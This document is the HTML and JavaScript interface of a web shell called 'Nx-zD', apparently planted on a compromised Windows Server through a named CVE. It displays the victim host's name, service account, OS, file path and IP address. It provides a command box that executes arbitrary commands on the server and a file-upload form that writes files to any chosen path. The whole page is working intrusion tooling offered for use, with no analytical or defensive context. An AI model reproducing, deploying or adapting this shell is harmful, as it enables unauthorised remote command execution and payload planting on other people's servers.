<html><head><title>Nx-zD</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{background:#0a0a0a;color:#b0b0b0;font-family:Consolas,'Courier New',monospace;padding:20px}
.hd{display:flex;align-items:center;gap:14px;border-bottom:1px solid #1a1a1a;padding-bottom:12px;margin-bottom:16px}
.hd b{color:#f00;font-size:22px}
.hd small{color:#333;font-size:11px}
.nfo{background:#0d0d0d;border:1px solid #1a1a1a;border-radius:4px;padding:12px 14px;margin-bottom:14px;font-size:12px;line-height:2.1}
.nfo em{font-style:normal;color:#f00;margin-right:4px}
.nfo span{color:#0f0}
.sc{background:#0d0d0d;border:1px solid #1a1a1a;border-radius:4px;padding:14px;margin-bottom:12px}
.sc h3{color:#f00;font-size:13px;margin-bottom:10px}
input[type=text]{width:100%;background:#111;color:#0f0;border:1px solid #222;border-radius:3px;padding:8px 10px;font-family:inherit;font-size:13px;outline:0}
input[type=text]:focus{border-color:#f00}
input[type=file]{color:#555;font-size:12px;margin:8px 0}
.bt{background:#a00;color:#fff;border:0;border-radius:3px;padding:7px 22px;cursor:pointer;font-family:inherit;font-size:12px;margin-top:8px}
.bt:hover{background:#e00}
#out{background:#060606;border:1px solid #1a1a1a;border-radius:3px;padding:12px;margin-top:12px;white-space:pre-wrap;word-break:break-all;font-size:12px;color:#0f0;max-height:420px;overflow:auto;display:none}
#um{margin-top:10px;font-size:12px;padding:8px 10px;border-radius:3px;display:none}
.ok{display:block;background:#001a00;border:1px solid #030;color:#0f0}
.er{display:block;background:#1a0000;border:1px solid #300;color:#f44}
.ft{text-align:center;color:#1a1a1a;font-size:10px;margin-top:22px}
</style></head><body>
<div class="hd"><b>&#9760; Nx-zD</b><small>CVE-2026-142748 &middot; Nxploited</small></div>
<div class="nfo">
<em>Host:</em> <span>vm-m-xvkh7wkj</span> &nbsp;&nbsp;
<em>User:</em> <span>nt authority\local service</span> &nbsp;&nbsp;
<em>OS:</em> <span>Windows NT VM-M-XVKH7WKJ 10.0 build 20348 (Windows Server 2022) AMD64</span><br/>
<em>Path:</em> <span>C:\Users\Administrator\Desktop\Nx</span> &nbsp;&nbsp;
<em>IP:</em> <span>102.220.160.82</span> &nbsp;&nbsp;
<em>PHP:</em> <span>8.4.28</span>
</div>
<div class="sc">
<h3>&#10217; Command Execution</h3>
<input type="text" id="cmd" placeholder="whoami" onkeydown="if(event.key==='Enter')run()"/>
<button class="bt" onclick="run()">Execute</button>
<div id="out"></div>
</div>
<div class="sc">
<h3>&#10217; File Upload</h3>
<input type="text" id="dst" placeholder="Upload path (empty = current dir)" value="C:\Users\Administrator\Desktop\Nx"/>
<input type="file" id="uf"/><br/>
<button class="bt" onclick="up()">Upload</button>
<div id="um"></div>
</div>
<div class="ft">Nx-zD &middot; Nxploited ( Khaled Alenazi )</div>
<script>
function run(){var c=document.getElementById('cmd').value;if(!c)return;var o=document.getElementById('out');o.style.display='block';o.textContent='Executing...';o.style.color='#555';var x=new XMLHttpRequest();x.open('GET','?c='+encodeURIComponent(c),true);x.onload=function(){o.style.color='#0f0';o.textContent=x.responseText||'(no output)'};x.onerror=function(){o.style.color='#f44';o.textContent='Request failed'};x.send()}
function up(){var f=document.getElementById('uf').files[0];if(!f){alert('Select a file');return}var d=document.getElementById('dst').value,m=document.getElementById('um');m.style.display='block';m.className='ok';m.textContent='Uploading '+f.name+' ...';var fd=new FormData();fd.append('f',f);fd.append('d',d);var x=new XMLHttpRequest();x.open('POST','',true);x.onload=function(){var r=x.responseText;if(r.indexOf('OK:')===0){m.className='ok';m.textContent='\u2713 Uploaded: '+r.substring(3)}else{m.className='er';m.textContent='\u2717 '+r}};x.onerror=function(){m.className='er';m.textContent='\u2717 Upload failed'};x.send(fd)}
</script>
</body></html>
